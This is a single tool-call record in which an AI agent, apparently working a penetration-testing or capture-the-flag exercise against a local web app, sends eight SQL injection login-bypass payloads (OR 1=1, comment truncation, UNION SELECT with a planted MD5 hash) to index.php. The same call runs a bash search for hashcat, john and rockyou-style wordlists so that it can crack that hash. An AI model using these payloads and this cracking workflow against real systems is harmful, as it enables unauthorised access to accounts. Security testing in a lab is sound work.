# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"若某组合返回 Success 则获得会话；否则保持 password/username 分支","identifier":"login_bypass_payload_sweep","params":{"concurrent":1,"form":{"password":"{{params(p)}}","submit":"Login","username":"{{params(u)}}"},"fuzztag":true,"keyword":"response","max-requests":8,"method":"POST","timeout":20,"url":"http://127.0.0.1:32938/index.php","variables":{"p":["x","x","x","7d39307ae824e70052c0aa16816a9b16","7d39307ae824e70052c0aa16816a9b16","' OR '1'='1","7d39307ae824e70052c0aa16816a9b16","x"],"u":["admin' OR 1=1 -- -","admin'#","admin' -- -","x' UNION SELECT '7d39307ae824e70052c0aa16816a9b16' -- -","x' UNION SELECT 0x3764333933303761653832346537303035326330616131363831366139623136 -- -","admin","admin","admin' AND '1'='1"]}},"reason":"批量测试登录绕过与 password 参数注入的 8 种组合","tool_name":"do_http_request"},{"identifier":"check_local_cracking_resources","params":{"command":"which hashcat john 2\u003e/dev/null; ls /usr/share/wordlists 2\u003e/dev/null | head; ls -la /home/djx 2\u003e/dev/null | head -20; echo '=== crackstation-ish local files ==='; find /home/djx -maxdepth 3 -iname '*rockyou*' -o -maxdepth 3 -iname '*wordlist*' 2\u003e/dev/null | head -10","timeout":30},"reason":"检查本机是否有 hashcat/john 与字典可用于破解该 MD5","tool_name":"bash"}],"identifier":"sweep_login_bypass_and_check_crackers"}
```

